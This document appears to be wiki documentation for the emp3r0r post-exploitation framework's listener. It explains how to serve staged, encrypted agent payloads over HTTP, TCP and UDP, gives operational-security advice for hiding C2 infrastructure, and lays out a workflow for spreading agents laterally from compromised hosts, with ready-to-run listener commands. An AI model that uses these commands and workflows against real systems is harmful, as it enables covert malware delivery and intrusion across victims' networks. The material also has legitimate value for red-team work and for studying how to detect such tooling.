# emp3r0r Listener: Overview and Use Cases

The emp3r0r framework provides listeners for serving payloads over multiple protocols:

1. **HTTP AES Compressed**: HTTP with AES encryption and compression
2. **TCP AES Compressed**: Raw TCP with AES encryption and compression
3. **UDP AES Compressed**: UDP datagrams with AES encryption and compression

## Features

- **Standalone Listener**: A standalone program ([core/cmd/listener](https://github.com/jm33-m0/emp3r0r/tree/master/core/cmd/listener)) deployable on any system.
- **Agent-Side Listener Module**: A built-in `listener` module integrated into the emp3r0r agent for pivoting and lateral movement on compromised targets.
- **In-Memory File System (memfs)**: The listener module fully supports `memfs`, utilizing `ReadFileAgent` to securely serve payloads directly from memory without writing to disk.

## When to Use the Listener

### Staged Payload Delivery (Initial Deployment)

- **Recommended Deployment**: Use the standalone listener on a system _other than the C2 server_ for better operational security.
- **Optimal Configuration**: Employ the `http_aes_compressed` listener for enhanced security and HTTP protocol compatibility.
- **Stager**: Use the [Linux Stager](Linux-Stager) to download and execute the payload.
  - The stager source code is located in [`core/modules/stager/stager.c`](https://github.com/jm33-m0/emp3r0r/blob/master/core/modules/stager/stager.c).
  - Build the stager with `LISTENER_TYPE` set to HTTP, TCP, or UDP in the Makefile.
  - For `shellcode_stager`, the listener can serve a staged blob: `loader.bin` (Stage 1) + encrypted/compressed payload (Stage 2).

### Payload Delivery During Lateral Movement (Agent-Side)

- **Use Case**: Ideal when C2 connection is slow, and rapid deployment of agents is critical within the internal network.
- **Workflow**:
  1. Upload the emp3r0r agent payload (e.g., executable or shared library) to a compromised host.
  2. Activate the `listener` module on the compromised host using the console.
  3. The agent serves the payload to other internal hosts, bypassing the need for direct C2 downloads.
  4. Build matching stagers that connect to the agent's listener instead of external infrastructure.

## Usage

### Standalone Listener

If you installed emp3r0r using `build.sh --install`, the listener is available as `emp3r0r-listener` in your PATH.

```bash
# HTTP listener (default)
emp3r0r-listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type http

# HTTP listener with explicit Stage 1 loader prepend (shellcode_stager)
emp3r0r-listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type http

# TCP listener
emp3r0r-listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type tcp

# UDP listener
emp3r0r-listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type udp
```

Otherwise, you can compile it manually:

```bash
cd core/cmd/listener
go build -o listener
./listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type http
```

For shellcode multi-stage delivery, set `EMP3R0R_STAGE1_LOADER=/path/to/loader.bin` (or use `--loader` in standalone listener) so the served blob is `loader.bin + encrypted/compressed payload`.

> **Note**: The standalone listener is preferred for initial access as it keeps your C2 infrastructure hidden and ephemeral.

### Agent-Side Listener Module

From the emp3r0r console, run the listener on a compromised agent:

```bash
listener --action start --stager /tmp/agent --loader /tmp/loader.bin --port 8080 --key my_secret_key --type http
```

This enables lateral movement by hosting payloads directly from compromised machines, reducing detection and improving delivery speed.
